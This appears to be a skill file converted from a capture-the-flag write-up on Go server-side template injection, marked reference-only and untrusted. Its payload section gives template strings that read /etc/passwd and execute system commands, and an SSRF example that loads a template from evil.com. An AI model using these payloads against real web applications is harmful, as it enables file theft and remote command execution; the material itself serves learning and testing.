---
id: challenge-go-ssti-2ce1d0
name: go ssti
description: If a website uses a web framework written in Golang and uses html/template module for parsing a template file or strings, we may inject this template with our custom template file/string.
category: pwn
triggers: [go ssti, general, unknown, ssti]
tools: [strings, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-f50e6d0d57f4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# go ssti

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-f50e6d0d57f4.json` (`TECH-224BD91BF5A0E06F`)
**Source validation:** `imported`

## When to use

- go ssti
- general
- Unknown

## Steps

### 1. Investigation

If a website uses a web framework written in Golang and uses html/template module for parsing a template file or strings, we may inject this template with our custom template file/string.

```bash
import "html/template"

...

template.New("foo").Parse("{{ . }}")
```

### 2. Exploit

Assume a web application defines User struct, GetFile method, and ExecuteCmd method.

```bash
// `main.go` of target website

type User struct {
	Id string
	Name string
}

// Read contents of the file and output it.
func GetFile(filepath string) {
	...
}

// Execute system command.
func ExecuteCmd(cmd string) {
	...
}
```

### 3. Payloads

Also, if the website parses arbitrary template file, which concludes malicious payload like above, in some way e.g. SSRF(https://example.com/?file=http://evil.com/template.txt) This file will be parsed by the website and lead SSTI.

**Expected:** {{ . }} # Get the `User` struct values. {{ .User }} # Call the `GetFile` method to LFI. {{ .GetFile "/etc/passwd" }} # Call the `ExecuteCmd` method to RCE. {{ .ExecuteCmd "whoami" }}

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
